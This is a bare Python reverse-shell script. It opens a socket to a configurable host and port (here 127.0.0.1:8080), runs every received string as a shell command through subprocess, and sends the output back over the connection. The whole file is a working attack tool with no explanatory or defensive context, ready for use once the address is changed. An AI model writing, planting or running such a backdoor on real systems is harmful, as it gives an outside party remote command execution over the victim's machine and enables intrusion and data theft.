import socket
import subprocess
import sys
 
RHOST = "127.0.0.1"
RPORT = 8080
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((RHOST, RPORT))
 
while True:
     data = s.recv(1024)
     conn = subprocess.Popen(data, shell=True, stdout=subprocess.PIPE,
                             stderr=subprocess.PIPE, stdin=subprocess.PIPE)
     STDOUT, STDERR = conn.communicate()
     s.send(STDOUT)
s.close()
